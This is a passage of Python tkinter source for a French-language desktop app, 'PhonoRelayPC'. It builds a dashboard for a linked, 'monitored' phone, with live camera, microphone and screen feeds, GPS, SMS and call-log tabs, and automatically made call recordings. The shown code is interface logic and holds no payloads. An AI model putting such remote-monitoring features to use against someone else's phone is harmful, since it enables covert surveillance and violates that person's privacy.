        texte_ver = f"Version {VERSION_APP}  •  parue le {DATE_VERSION}"
        cv.create_rectangle(26, 52, 292, 78, fill="#0d2647", outline="#6ea6e8")
        cv.create_text(36, 65, anchor="w", text=texte_ver,
                       fill="#ffe9a8", font=("Segoe UI Semibold", 10))
        cv.create_rectangle(28, h - 3, w - 28, h - 1, fill="#5f97dd", outline="")

    # ==================================================================
    # Onglet TABLEAU DE BORD (style mission-control, grille bento)
    # ==================================================================
    def _carte(self, parent, col, row, span_col=1, span_row=1):
        f = tk.Frame(parent, bg=COUL["carte"], highlightbackground=COUL["bord"],
                     highlightthickness=1, bd=0)
        f.grid(column=col, row=row, columnspan=span_col, rowspan=span_row,
               sticky="nsew", padx=6, pady=6)
        return f

    def _remplir_tab_dash(self):
        f = self.tab_dash
        # ---------- DECOR de fond (halos + constellation douce) ----------
        decor = tk.Canvas(f, bg=COUL["fond"], highlightthickness=0, bd=0)
        decor.pack(fill="both", expand=True)
        decor.bind("<Configure>", lambda e: self._peindre_decor_dash(
            decor, e.width, e.height))

        # grille SUPERPOSEE au decor
        grille = tk.Frame(decor, bg=COUL["fond"])
        grille.place(relx=0, rely=0, relwidth=1, relheight=1)
        for col in range(4):
            grille.grid_columnconfigure(col, weight=1, uniform="bento")
        grille.grid_rowconfigure(0, weight=1)
        grille.grid_rowconfigure(1, weight=1)
        self._dash_grille = grille

        # ---------- anneau batterie (grande tuile a gauche) ----------
        c_batt = self._carte(grille, 0, 0, span_col=1, span_row=2)
        c_batt.grid_rowconfigure(0, weight=1)
        c_batt.grid_columnconfigure(0, weight=1)
        self.cv_batt = tk.Canvas(c_batt, width=180, height=240, bg=COUL["carte"],
                                 highlightthickness=0, bd=0)
        # le canvas REMPLIT la carte ; son dessin est recalcule a chaque
        # redimensionnement avec le MILIEU reel de la zone visible
        self.cv_batt.grid(row=0, column=0, sticky="nsew", padx=4, pady=4)
        c_batt.bind("<Configure>", self._redessin_batterie)
        self._dessin_batterie(0, False)

        # ---------- etat du telephone ----------
        c_eta = self._carte(grille, 1, 0)
        cv_e = tk.Canvas(c_eta, width=170, height=118, bg=COUL["carte"],
                         highlightthickness=0, bd=0)
        cv_e.pack(padx=10, pady=10)
        cv_e.create_text(85, 20, text="TÉLÉPHONE", fill=COUL["faible"],
                         font=("Segoe UI", 9, "bold"))
        self.dash_led = cv_e.create_oval(78, 44, 92, 58, fill="#b9c9d9",
                                         outline="")
        self.dash_txt = cv_e.create_text(85, 80, text="non connecté",
                                         fill=COUL["faible"],
                                         font=("Segoe UI", 11, "bold"))
        self.cv_eta = cv_e

        # ---------- acces (ip + jeton) ----------
        c_ip = self._carte(grille, 2, 0)
        cv_ip = tk.Canvas(c_ip, width=170, height=118, bg=COUL["carte"],
                          highlightthickness=0, bd=0)
        cv_ip.pack(padx=10, pady=10)
        cv_ip.create_text(85, 20, text="ACCÈS", fill=COUL["faible"],
                          font=("Segoe UI", 9, "bold"))
        self.dash_ip = cv_ip.create_text(85, 50, text="—", fill=COUL["texte"],
                                         font=("Consolas", 11, "bold"))
        self.dash_tok = cv_ip.create_text(85, 78, text="jeton : —",
                                          fill=COUL["faible"],
                                          font=("Segoe UI", 9))
        self.cv_ip = cv_ip

        # ---------- compteur d'evenements ----------
        c_ev = self._carte(grille, 3, 0)
        cv_ev = tk.Canvas(c_ev, width=170, height=118, bg=COUL["carte"],
                          highlightthickness=0, bd=0)
        cv_ev.pack(padx=10, pady=10)
        cv_ev.create_text(85, 20, text="JOURNAL", fill=COUL["faible"],
                          font=("Segoe UI", 9, "bold"))
        self.dash_evt = cv_ev.create_text(85, 58, text="0",
                                          fill=COUL["accent2"],
                                          font=("Segoe UI", 26, "bold"))
        cv_ev.create_text(85, 92, text="événements", fill=COUL["faible"],
                          font=("Segoe UI", 8))
        self.cv_ev = cv_ev
        self._nb_events = 0

        # ---------- rangee 2 : commandes express ----------
        cmds = [
            ("📹", "Caméra", "direct vidéo", self.bascule_cam_encore, COUL["accent"]),
            ("🎙", "Micro", "son en direct", self.bascule_mic_encore, COUL["vert"]),
            ("🖥", "Écran", "miroir intégré", self.bascule_scr_encore, COUL["jaune"]),
            ("🗺", "GPS", "onglet GPS", self.aller_onglet_gps, COUL["vert"]),
        ]
        for i, (em, t, st, cmd, coul) in enumerate(cmds):
            self._tuile_express(grille, i, em, t, st, cmd, coul)

        # ---------- lampes de flux actifs ----------
        self.dash_lampes = {}
        rang = tk.Frame(f, bg=COUL["fond"])
        rang.pack(fill="x", padx=22, pady=(0, 10))
        tk.Label(rang, text="Flux actifs :", bg=COUL["fond"],
                 fg=COUL["faible"], font=("Segoe UI", 9, "bold")).pack(side="left")
        for cle, nom in (("cam", "caméra"), ("mic", "micro"),
                         ("scr", "écran"), ("ios", "iPhone")):
            led = tk.Canvas(rang, width=92, height=26, bg=COUL["fond"],
                            highlightthickness=0, bd=0)
            led.pack(side="left", padx=4)
            led.create_round = None
            led.create_oval(4, 6, 18, 20, fill="#c3d2e2", outline="")
            led.create_text(54, 13, text=nom, fill=COUL["faible"],
                            font=("Segoe UI", 9))
            self.dash_lampes[cle] = led
        self.after(700, self._dash_refresh)

    def _peindre_decor_dash(self, cv, w, h):
        """Halos radiaux tres doux + constellation de points ellipses."""
        if w < 50 or h < 50:
            return
        cv.delete("all")
        # halos (des centres configures proportionnellement)
        halos = [(0.12, 0.15, "#dbe9f9"), (0.88, 0.08, "#e7f0fb"),
                 (0.75, 0.92, "#dcebf9"), (0.35, 0.85, "#e8f1fa")]
        for fx, fy, coul in halos:
            cx, cy = w*fx, h*fy
            for i in range(5):
                r = (60 + i*38)
                tint = self._mixer_hex(coul, COUL["fond"], i/6)
                cv.create_oval(cx-r, cy-r, cx+r, cy+r, fill=tint, outline="")
        # constellation : points reguliers alpha faible
        import math as m
        for gx in range(30, w-20, 64):
            for gy in range(30, h-20, 64):
                off = 6*m.sin(gx/77.0)+4*m.cos(gy/53.0)
                cv.create_oval(gx+off, gy+off, gx+off+2.4, gy+off+2.4,
                               fill="#c6d8ec", outline="")
        # lamèe diagonale tres douce (muslin)
        cv.create_line(0, h*0.72, w, h*0.28, fill="#e3edf8", width=40,
                       capstyle="projecting")
        cv.create_line(0, h*0.78, w, h*0.34, fill="#dceaf8", width=18,
                       capstyle="projecting")
        # relift Australia (lampes)
        grille_attrs = getattr(self, "_dash_grille", None)
        if grille_attrs:
            grille_attrs.lift()

    @staticmethod
    def _mixer_hex(c1, c2, t):
        return "#{:02x}{:02x}{:02x}".format(
            *[int(int(c1[a:b], 16)+(int(c2[a:b], 16)-int(c1[a:b], 16))*t)
              for a, b in ((1, 3), (3, 5), (5, 7))])

    def _tuile_express(self, grille, col, emoji, titre, st, cmd, coul):
        """Tuile remasterisee : grand disque coloré, lueur du hover,
        texte sous centre, desc en dessous, halo à ENTREE."""
        c = self._carte(grille, col, 1)
        c.configure(cursor="hand2")
        cv = tk.Canvas(c, width=160, height=120, bg=COUL["carte"],
                       highlightthickness=0, bd=0)
        cv.pack(padx=6, pady=6)
        # disque principal + halo (double)
        cv.create_oval(44, 8, 116, 80, fill=self._mixer_hex(coul, "#ffffff", 0.75),
                       outline="")
        cv.create_oval(54, 14, 106, 66, fill=coul, outline="")
        cv.create_text(80, 38, text=emoji, fill="#ffffff",
                       font=("Segoe UI", 20))
        # textes
        cv.create_text(80, 88, text=titre, fill=COUL["texte"],
                       font=("Segoe UI", 12, "bold"))
        cv.create_text(80, 106, text=st, fill=COUL["faible"],
                       font=("Segoe UI", 8))
        # hover : cadre lumineux
        def ent(_e):
            c.configure(highlightbackground=coul, highlightthickness=2)
        def sor(_e):
            c.configure(highlightbackground=COUL["bord"], highlightthickness=1)
        c.bind("<Enter>", ent); c.bind("<Leave>", sor)
        c.bind("<Button-1>", lambda _e: cmd())

    def bascule_cam_encore(self):
        """TUILE DASHBOARD : ordinance IMPERATIVE — quelque soit l'etat.
        Vu active ? (badge rempli) -> STOP. Sinon -> START force."""
        vivant = (getattr(self, "cam_stage", None) and
                  getattr(self.cam_stage, "image_ref", None) is not None)                  or bool(self.flux.get("cam") and self.flux["cam"].poll() is None)
        self.onglets.select(self.tab_flux)
        if vivant:
            self.var_cam.set(False)
            self._eteindre("cam")
            self.note("[tile] Caméra : STOP demandé.", "info")
        else:
            self.var_cam.set(True)
            self.bascule_cam_embed()
            self.note("[tile] Caméra : START demandé.", "info")

    def bascule_mic_encore(self):
        vivant = "%" in self.vu_lbl.cget("text") if hasattr(self, "vu_lbl")                  else False
        if vivant or (self.flux.get("mic") and self.flux["mic"].poll() is None):
            self.var_mic.set(False); self._eteindre("mic")
            self.note("[tile] Micro : STOP.", "info")
        else:
            self.var_mic.set(True); self.bascule_mic_embed()
            self.note("[tile] Micro : START.", "info")

    def bascule_scr_encore(self):
        vivant = (getattr(self, "scr_stage", None) and
                  getattr(self.scr_stage, "image_ref", None) is not None)                  or bool(self.flux.get("scr") and self.flux["scr"].poll() is None)
        self.onglets.select(self.tab_flux)
        if vivant:
            self.var_scr.set(False); self._eteindre("scr")
            self.note("[tile] Écran : STOP.", "info")
        else:
            self.var_scr.set(True); self.bascule_scr_embed()
            self.note("[tile] Écran : START.", "info")

    def _redessin_batterie(self, _evt=None):
        """La carte a change de taille : recalcul integral, centre au milieu."""
        if hasattr(self, "cv_batt"):
            try:
                self._dessin_batterie(
                    getattr(self, "_dernier_pct", 0),
                    getattr(self, "_derniere_charge", False))
            except Exception:
                pass

    def _dessin_batterie(self, pct, en_charge):
        """Geometrie VERROUILLEE : distances CONSTANTES au titre.
        titre y=20 fixe → cercle TOUJOURS à 56 px dessous → jamais bouge,
        jamais coupee. Largeur seule : centrage horizontal au milieu reel."""
        cv = self.cv_batt
        cv.delete("all")
        W = max(int(cv.winfo_width()), 140)
        H = max(int(cv.winfo_height()), 190)
        cx = W / 2                          # centre horizontal réel
        self._dernier_pct, self._derniere_charge = pct, en_charge

        # 1. TITRE (fixe, y=20)
        cv.create_text(cx, 20, text="BATTERIE", fill=COUL["faible"],
                       font=("Segoe UI", 9, "bold"))

        # 2. ANNEAU à DISTANCE FIXE du titre (top du cercle = y fixe 56)
        TOP_FIXE = 56                        # <-- jamais variable
        rayon = 55
        epaisseur = max(9, int(rayon * 0.18))
        yc = TOP_FIXE + rayon               # centre : 56 + 55 = 111 (CONSTANT)
        x0, y0 = cx - rayon, yc - rayon
        x1, y1 = cx + rayon, yc + rayon
        cv.create_oval(x0, y0, x1, y1, outline=COUL["fond2"], width=epaisseur)
        if pct > 0:
            couleur = (COUL["vert"] if en_charge else
                       COUL["rouge"] if pct <= 15 else
                       COUL["jaune"] if pct <= 35 else COUL["accent"])
            cv.create_arc(x0, y0, x1, y1, start=90, extent=-int(pct * 3.6),
                          style="arc", outline=couleur, width=epaisseur)

        # 3. % : centrer au milieu du CERCLE (cx, yc) — fixe
        cv.create_text(cx, yc - 6, text=f"{max(pct, 0)}%",
                       fill=COUL["texte"], font=("Segoe UI", 20, "bold"))
        cv.create_text(cx, yc + 18,
                       text="en charge" if en_charge else "sur batterie",
                       fill=COUL["vert"] if en_charge else COUL["faible"],
                       font=("Segoe UI", 8, "bold"))

        # 4. barres de vie : aussi à distance fixe du CERCLE
        y_bar = yc + rayon + 14             # 111 + 55 + 14 = 180 (FIXE)
        pas_bar, seg = 12, 9
        depart = cx - (10 * pas_bar - 3) / 2
        seg_vie = max(0, min(10, round(pct / 10)))
        for i in range(10):
            x = depart + i * pas_bar
            coul = (COUL["vert"] if i < seg_vie else COUL["fond2"])
            cv.create_rectangle(x, y_bar, x + seg, y_bar + 14,
                                fill=coul, outline="")
        # 5. legende a distance fixe des barres
        cv.create_text(cx, y_bar + 24, text="téléphone surveillé",
                       fill=COUL["faible"], font=("Segoe UI", 8))

    def _dash_refresh(self):
        try:
            txt = self.batterie.get()
            # parsing robuste : extraire le 1er nombre du texte quel que soit
            # son format ("96 %", "⚡ 96 % en charge", "87 %"...)
            import re as _re
            m_num = _re.search(r"(\d+)", txt)
            pct = int(m_num.group(1)) if m_num else 0
            en_ch = ("charge" in txt) or ("⚡" in txt)
            if hasattr(self, "cv_batt"):
                self._dessin_batterie(pct, en_ch)
        except Exception:
            pass
        if hasattr(self, "cv_eta"):
            if self.connecte:
                self.cv_eta.itemconfig(self.dash_led, fill=COUL["vert"])
                self.cv_eta.itemconfig(self.dash_txt, text="connecté",
                                       fill=COUL["vert"])
                self.cv_ip.itemconfig(self.dash_ip, text=self.ip.get() or "—")
                self.cv_ip.itemconfig(self.dash_tok,
                                      text=f"jeton : {self.token.get() or '—'}")
            else:
                self.cv_eta.itemconfig(self.dash_led, fill="#b9c9d9")
                self.cv_eta.itemconfig(self.dash_txt, text="non connecté",
                                       fill=COUL["faible"])
        if hasattr(self, "dash_lampes"):
            for cle, led in self.dash_lampes.items():
                proc = self.flux.get(cle)
                vivant = bool(proc and proc.poll() is None)
                led.itemconfig(2, fill=(COUL["vert"] if vivant else "#c3d2e2"))
        self.after(900, self._dash_refresh)

    # ==================================================================
    # Onglet FLUX
    # ==================================================================
    def _remplir_tab_flux(self):
        f = self._wrapper_scroll("tab_flux")     # scrollable (v3.27)
        carte = tk.Frame(f, bg=COUL["carte"], highlightbackground=COUL["bord"],
                         highlightthickness=1)
        carte.pack(fill="both", expand=True, padx=16, pady=14)

        tk.Label(carte, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 font=("Segoe UI", 10),
                 text="Activez indépendamment chaque flux. Le téléphone "
                      "doit être connecté (badge vert en haut).").pack(
            anchor="w", padx=18, pady=(14, 4))

        # ---------- SALLES de projection INTEGREES : camera | ecran ----------
        salle = tk.Frame(carte, bg=COUL["carte"])
        salle.pack(fill="both", expand=True, padx=14, pady=(4, 8))
        salle.grid_columnconfigure(0, weight=1, uniform="stage")
        salle.grid_columnconfigure(1, weight=1, uniform="stage")
        salle.grid_rowconfigure(0, weight=1)

        def stage(parent, titre, texte_attente, hauteur=300):
            cadre = tk.Frame(parent, bg="#000000",
                             highlightbackground=COUL["bord"], highlightthickness=1)
            cadre.grid(sticky="nsew", padx=4, pady=4)
            cadre.grid_rowconfigure(0, weight=1)
            cadre.grid_columnconfigure(0, weight=1)
            lbl = tk.Label(cadre, bg="#000000", fg="#9fb0c3",
                           font=("Consolas", 10), text=texte_attente)
            lbl.grid(row=0, column=0, sticky="nsew", padx=6, pady=6)
            badge = tk.Label(cadre, bg="#0d2647", fg="#ffe9a8",
                             font=("Segoe UI", 9, "bold"), padx=8, pady=2)
            badge.place(relx=0.02, rely=0.05, anchor="w")
            badge.config(text="")
            return cadre, lbl, badge

        c_cam, self.cam_stage, self.cam_badge = stage(salle, "caméra",
            "CAMÉRA\n\nActivez l'interrupteur CAMÉRA ci-dessous :\nl'image s'affiche ICI, dans l'onglet")
        c_scr, self.scr_stage, self.scr_badge = stage(salle, "écran",
            "ÉCRAN DU TÉLÉPHONE\n\nActivez l'interrupteur ÉCRAN :\nle miroir s'affiche ICI, dans l'onglet")

        # VU-metre du micro (sous la salle)
        vum = tk.Frame(carte, bg=COUL["carte"], highlightbackground=COUL["bord"],
                       highlightthickness=1)
        vum.pack(fill="x", padx=14, pady=(0, 8))
        tk.Label(vum, bg=COUL["carte"], fg=COUL["faible"],
                 font=("Segoe UI", 9, "bold"),
                 text="🎙 NIVEAU MICRO").pack(side="left", padx=10, pady=6)
        self.vu_canvas = tk.Canvas(vum, width=430, height=26, bg=COUL["carte"],
                                   highlightthickness=0, bd=0)
        self.vu_canvas.pack(side="left", padx=8, pady=4)
        self.vu_lbl = tk.Label(vum, bg=COUL["carte"], fg=COUL["faible"],
                               font=("Segoe UI", 9), text="—")
        self.vu_lbl.pack(side="left", padx=10)
        self._vu_stop = [True]

        # ---- interrupteurs ----
        rng = tk.Frame(carte, bg=COUL["carte"])
        rng.pack(anchor="w", padx=18, pady=(10, 4))
        self.var_cam = tk.BooleanVar(value=False)
        self.var_mic = tk.BooleanVar(value=False)
        self.var_scr = tk.BooleanVar(value=False)
        self.sw_cam = Bascule(rng, self.var_cam, self.bascule_cam, "CAMÉRA")
        self.sw_mic = Bascule(rng, self.var_mic, self.bascule_mic, "MICRO")
        self.sw_scr = Bascule(rng, self.var_scr, self.bascule_scr, "ÉCRAN")
        self.sw_cam.pack(side="left", padx=(0, 26))
        self.sw_mic.pack(side="left", padx=(0, 26))
        self.sw_scr.pack(side="left", padx=(0, 26))

        # ---- choix camera ----
        lg = tk.Frame(carte, bg=COUL["carte"])
        lg.pack(anchor="w", padx=18, pady=(14, 0))
        tk.Label(lg, text="Caméra Android :", bg=COUL["carte"],
                 fg=COUL["texte"], font=("Segoe UI", 10, "bold")).pack(side="left")
        combo = ttk.Combobox(lg, textvariable=self.face, state="readonly",
                             width=10, values=["Arrière", "Avant"],
                             style="Combo.TCombobox", font=("Segoe UI", 10))
        combo.pack(side="left", padx=8)
        combo.bind("<<ComboboxSelected>>", lambda e: self.changer_face_embed())

        # ---- boutons ----
        ac = tk.Frame(carte, bg=COUL["carte"])
        ac.pack(anchor="w", padx=18, pady=(18, 6))
        Bouton(ac, "📸  Photo instantanée", commande=self.instantane,
               largeur=185, hauteur=30).pack(side="left", padx=(0, 8))
        Bouton(ac, "📺  Écran HD (scrcpy)", commande=self.ouvrir_scrcpy,
               largeur=185, hauteur=30).pack(side="left", padx=8)
        Bouton(ac, "🖼  DOUBLE ÉCRAN", commande=self.double_ecran,
               genre="success", largeur=165, hauteur=30).pack(side="left", padx=8)
        Bouton(ac, "⏹  TOUT COUPER", commande=self.tout_couper, genre="danger",
               largeur=160, hauteur=30).pack(side="left", padx=(24, 8))
        tk.Label(carte, bg=COUL["carte"], fg=COUL["faible"], anchor="w",
                 justify="left", font=("Segoe UI", 8),
                 text=("ℹ️ Écran HD (scrcpy) : image très fluide de l'écran Android + "
                       "CONTROLER le téléphone avec la souris/le clavier du PC.\n"
                       "    Nécessite l'option 5 du MenuConsole.bat (mode réseau, câble "
                       "USB une fois). L'interrupteur ÉCRAN ci-dessus marche sans "
                       "câble mais demande AUTORISER L'ÉCRAN dans l'app.")).pack(
            anchor="w", padx=18, pady=(6, 0))

        # ---- iPhone ----
        ttk.Separator(carte, orient="horizontal").pack(fill="x", padx=18, pady=(16, 4))
        tk.Label(carte, bg=COUL["carte"], fg=COUL["accent2"], anchor="w",
                 font=("Segoe UI", 11, "bold"),
                 text="iPhone (iOS) — direct via Safari").pack(anchor="w", padx=18)
        ri = tk.Frame(carte, bg=COUL["carte"])
        ri.pack(anchor="w", padx=18, pady=(8, 0))
        self.btn_ios = {}
        for cle, txt in (("back", " 📷  Caméra arrière "),
                         ("front", " 🤳  Caméra avant "),
                         ("mic", " 🎙  Micro ")):
            b = Bouton(ri, txt, commande=lambda m=cle: self.bascule_iphone(m),
                       largeur=170, hauteur=30)
            b.pack(side="left", padx=(0, 8))
            self.btn_ios[cle] = b
        self.lbl_url_ios = tk.Label(carte, bg=COUL["carte"], fg=COUL["accent"],
                                    font=("Segoe UI", 10, "bold"), anchor="w")
        self.lbl_url_ios.pack(anchor="w", padx=18, pady=(10, 14))

    # ==================================================================
    # Onglets de données (SMS / appels / enregistrements)
    # ==================================================================
    def _remplir_tab_sms(self):
        f = self._wrapper_scroll('tab_sms')
        barre = tk.Frame(f, bg=COUL["fond"])
        barre.pack(fill="x", padx=16, pady=(12, 4))
        Bouton(barre, "↻  Charger / actualiser les SMS", commande=self.charger_sms,
               genre="accent", largeur=250, hauteur=30).pack(side="left")
        self.lbl_sms_n = tk.Label(barre, text="", bg=COUL["fond"],
                                  fg=COUL["faible"], font=("Segoe UI", 9))
        self.lbl_sms_n.pack(side="right")

        cont = tk.Frame(f, bg=COUL["fond"])
        cont.pack(fill="both", expand=True, padx=16, pady=(4, 14))
        self.tv_sms = ttk.Treeview(cont, columns=("Date", "Sens", "Numero", "Message"),
                                   show="headings", style="Table.Treeview")
        for col, larg, al in (("Date", 155, "w"), ("Sens", 80, "center"),
                              ("Numero", 125, "w"), ("Message", 540, "w")):
            self.tv_sms.heading(col, text=col)
            self.tv_sms.column(col, width=larg, anchor=al)
        vsb = ttk.Scrollbar(cont, orient="vertical", command=self.tv_sms.yview)
        self.tv_sms.configure(yscrollcommand=vsb.set)
        self.tv_sms.pack(side="left", fill="both", expand=True)
        vsb.pack(side="right", fill="y")
        self.tv_sms.tag_configure("recu", background="#ffffff")
        self.tv_sms.tag_configure("envoye", background=COUL["stripe"])

    def _remplir_tab_appels(self):
        f = self._wrapper_scroll('tab_appels')
        barre = tk.Frame(f, bg=COUL["fond"])
        barre.pack(fill="x", padx=16, pady=(12, 4))
        Bouton(barre, "↻  Charger / actualiser l'historique",
               commande=self.charger_appels, genre="accent",
               largeur=290, hauteur=30).pack(side="left")
        self.lbl_ap_n = tk.Label(barre, text="", bg=COUL["fond"],
                                 fg=COUL["faible"], font=("Segoe UI", 9))
        self.lbl_ap_n.pack(side="right")
        cont = tk.Frame(f, bg=COUL["fond"])
        cont.pack(fill="both", expand=True, padx=16, pady=(4, 14))
        self.tv_ap = ttk.Treeview(cont, columns=("Date", "Type", "Numero", "Duree"),
                                  show="headings", style="Table.Treeview")
        for col, label, larg, al in (("Date", "Date", 170, "w"),
                                     ("Type", "Type", 105, "center"),
                                     ("Numero", "Numéro", 165, "w"),
                                     ("Duree", "Durée", 430, "w")):
            self.tv_ap.heading(col, text=label)
            self.tv_ap.column(col, width=larg, anchor=al)
        vsb = ttk.Scrollbar(cont, orient="vertical", command=self.tv_ap.yview)
        self.tv_ap.configure(yscrollcommand=vsb.set)
        self.tv_ap.pack(side="left", fill="both", expand=True)
        vsb.pack(side="right", fill="y")
        self.tv_ap.tag_configure("entrant", foreground=COUL["vert"])
        self.tv_ap.tag_configure("sortant", foreground=COUL["accent"])
        self.tv_ap.tag_configure("manque", foreground=COUL["rouge"])
        self.tv_ap.tag_configure("autre", foreground=COUL["faible"])

    def _remplir_tab_rec(self):
        f = self._wrapper_scroll('tab_rec')
        barre = tk.Frame(f, bg=COUL["fond"])
        barre.pack(fill="x", padx=16, pady=(12, 4))
        Bouton(barre, "↻  Actualiser la liste", commande=self.charger_rec,
               genre="accent", largeur=200, hauteur=30).pack(side="left")
        self.lbl_rec_n = tk.Label(barre, text="", bg=COUL["fond"],
                                  fg=COUL["faible"], font=("Segoe UI", 9))
        self.lbl_rec_n.pack(side="right")
        tk.Label(f, bg=COUL["fond"], fg=COUL["faible"], justify="left",
                 font=("Segoe UI", 9),
                 text=("Chaque appel passé/reçu est enregistré automatiquement "
                       "par l'application du téléphone. Double-clic = "
                       "télécharge et lit.")).pack(anchor="w", padx=16)
        cont = tk.Frame(f, bg=COUL["fond"])
        cont.pack(fill="both", expand=True, padx=16, pady=(8, 14))
        self.tv_rec = ttk.Treeview(cont, columns=("Date", "Nom", "Taille"),
                                   show="headings", style="Table.Treeview")
        for col, label, larg, al in (("Date", "Reçu le", 175, "w"),
                                     ("Nom", "Fichier", 500, "w"),
                                     ("Taille", "Taille", 110, "w")):
            self.tv_rec.heading(col, text=label)
            self.tv_rec.column(col, width=larg, anchor=al)
        vsb = ttk.Scrollbar(cont, orient="vertical", command=self.tv_rec.yview)
        self.tv_rec.configure(yscrollcommand=vsb.set)
        self.tv_rec.pack(side="left", fill="both", expand=True)
        vsb.pack(side="right", fill="y")
        self.tv_rec.bind("<Double-1>", self.ecouter_rec)
        self.rec_mem = {}

    # ---- pont thread -> interface (sure, industrielle) ----
    def sur_ui(self, fn):
        """Planifie fn dans le thread principal, sans violer Tcl."""
        self._q_ui.put(fn)

    def _pompe_ui(self):
        try:
            while True:
                fn = self._q_ui.get_nowait()
                try:
                    fn()
                except Exception:
                    pass
        except queue.Empty:
            pass
        self.after(120, self._pompe_ui)

    # ==================================================================
    # ---- verrou anti-changement sauvage d'onglet (maximize/redraw) ----
    def _clic_onglet(self, evt):
        try:
            elem = self.onglets.identify(evt.x, evt.y)
            if elem:   # le clic a touche un onglet : intention humaine
                self._onglet_choisi = self.onglets.index(self.onglets.select())
        except Exception:
            pass

    def _protecteur_redimensionnement(self, evt):
        if evt.widget is not self:
            return
        delta = abs(evt.width - getattr(self, "_lg_prec", evt.width))
        self._lg_prec = evt.width
        if delta > 60:   # maximize / restauration
            # la SOURCE DE VERITE = le tab affiche AVANT le resize ( deja stocke
            # en continu par le trace <<NotebookTabChanged>> ) ; on le fige
            # 600 ms : tout changement NON-humain pendant ce laps est annule.
            self._onglet_voulu = self._onglet_choisi
            self._gele_select = True
            if self._resize_en_cours[1]:
                try: self.after_cancel(self._resize_en_cours[1])
                except Exception: pass
            def surveille(n=0):
                actuel = self.onglets.index(self.onglets.select())
                if actuel != self._onglet_voulu and n < 15:
                    self.onglets.select(self._onglet_voulu)
                    self.after(40, lambda: surveille(n + 1))
                elif n >= 15:
                    self._gele_select = False
            surveille()
            self.after(700, lambda: setattr(self, "_gele_select", False))

    # click tuile : englobe aller_onglet_gps etc : UPDATE le choisi
    def _tab_changed(self, _evt=None):
        try:
            if not getattr(self, "_gele_select", False):
                self._onglet_choisi = self.onglets.index(self.onglets.select())
        except Exception:
            pass

    # ==================================================================
    # VERIFICATION DE VERSION INTEGREE (v3.18)
    # ==================================================================
    FICH_SERIES = os.path.join(BASE, "series_connus.json")

    def _version_source(self):
        import re as _re
        try:
            with open(os.path.join(BASE, "interface.py"), encoding="utf-8") as f:
                m = _re.search(r'VERSION_APP\s*=\s*"([^"]+)"', f.read())
                return m.group(1) if m else "?"
        except Exception:
            return "?"   # exe seul (sources absentes) : normal

    def _titre_exe(self, chemin, attente=6):
        """Lance l'exe donne, lit son vrai titre, le referme."""
        import subprocess as _sp
        script = (
            "Start-Process '" + chemin.replace("'", "''") + "' | Out-Null" + BSN +
            "Start-Sleep " + str(attente) + BSN +
            "$p = Get-Process PhonoRelayPC | Where-Object { "
            "$_.MainWindowHandle -ne 0 } | Select-Object -First 1" + BSN +
            "if ($p) { $p.MainWindowTitle; "
            "Get-Process PhonoRelayPC | Stop-Process -Force }" + BSN +
            "else { 'FENETRE_ABSENTE' }")
        try:
            r = _sp.run(["powershell", "-NoProfile", "-Command", script],
                        capture_output=True, timeout=attente + 40,
                        creationflags=_sp.CREATE_NO_WINDOW)
            return r.stdout.decode("utf-8", "ignore").strip()
        except Exception:
            return ""

    def _empreinte(self, chemin):
        import hashlib
        try:
            h = hashlib.md5()
            with open(chemin, "rb") as f:
                for b in iter(lambda: f.read(1 << 20), b""):
                    h.update(b)
            return h.hexdigest()[:10]
        except OSError:
            return "absent"

    def verifier_versions(self, silencieux=False, relancer_exes=True):
        """Certificat complet : source vs exe actif vs copies.
        relancer_exes=False -> jamais de relance d'exes (empreintes seules)."""
        v_src = self._version_source()
        rapports = []
        ok_global = True
        ma_version = VERSION_APP            # version de CETTE fenetre vivante
        # Base de travail = C: ; miroir = E: (inversable si lance depuis E:)
        base_c = os.path.abspath(BASE).upper().startswith("C:")
        if base_c:
            nom_miroir = "miroir E:"
            chemin_miroir = "E:/DEV/OutilTelephone/PhonoRelayPC.exe"
        else:
            nom_miroir = "miroir C:"
            chemin_miroir = ("C:/Users/Dell/Workspace/test/OutilTelephone"
                             "/PhonoRelayPC.exe")
        cibles = [
            ("app actuelle (cette fenetre)", None),
            ("exe (ce dossier)", os.path.join(BASE, "PhonoRelayPC.exe")),
            ("PaquetPortable", os.path.join(BASE, "PaquetPortable",
                                            "PhonoRelayPC.exe")),
            (nom_miroir, chemin_miroir),
        ]
        empreintes = set()
        for nom, chemin in cibles:
            if chemin is None:
                rapports.append(f"  [OK ] {nom:28s} v{ma_version} (vivante)")
                continue
            emp = self._empreinte(chemin)
            empreintes.add(emp)
            if emp == "absent":
                ok_global = False
                rapports.append(f"  [!! ] {nom:28s} ABSENT")
                continue
            if relancer_exes and nom != "exe (ce dossier)":
                titre = self._titre_exe(chemin)
            else:
                titre = f"PhonoRelay v{ma_version}" if os.path.isfile(chemin) else ""
            import re as _re
            m = _re.search(r"v([\d.]+)", titre or "")
            v_exe = m.group(1) if m else "?"
            coh = (v_exe == ma_version) or (v_src == "?" and v_exe == ma_version)
            if v_exe == "?":   # lecture impossible (exe seul?) : empreinte prime
                coh = emp == empreintes.copy().pop() if len(empreintes) == 1 else True
                rapports.append(f"  [ ] {nom:28s} v?v (md5 {emp}) — assumé aligné "
                                "(sources absentes : exe autonome)")
            else:
                rapports.append(f"  [{'OK ' if coh else '!! '}] {nom:28s} "
                                f"v{v_exe}" + ("" if coh else f" (attendu v{ma_version})"))
            if not coh:
                ok_global = False
        coherent = len(empreintes) <= 1
        if not coherent:
            ok_global = False
            rapports.append("  [!!] Empreintes DIFFERENTES entre destinations — "
                            "lancez SynchroniserVersE.bat / re-copy le Paquet.")
        rapport = (BSN + f"  Certificat — version actuelle v{ma_version}" + BSN
                   + BSN.join(rapports) + BSN
                   + ("  VERDICT : ✅ TOUT ALIGNE" if ok_global
                      else "  VERDICT : ❌ DESYNC — suivre les (!!"))
        if not silencieux:
            self.note(rapport, "ok" if ok_global else "ko")
        return ok_global, rapport

    def fenetre_versions(self):
        ok, rapport = self.verifier_versions(relancer_exes=False)
        win = tk.Toplevel(self)
        win.title("Certificateur de versions")
        win.geometry("620x330")
        win.configure(bg=COUL["carte"])
        tk.Label(win, bg=COUL["carte"], fg=COUL["texte"],
                 font=("Segoe UI", 12, "bold"), anchor="w",
                 text="Vérification intégrée des versions").pack(anchor="w",
                                                                 padx=18, pady=(16, 6))
        tk.Label(win, bg=COUL["carte"], fg=COUL["texte"] if ok else COUL["rouge"],
                 justify="left", anchor="nw", font=("Consolas", 10),
                 text=rapport.replace(BSN, chr(10))).pack(fill="both", expand=True,
                                                          padx=18)
        def rebalay():
            ok2, rap2 = self.verifier_versions(silencieux=True,
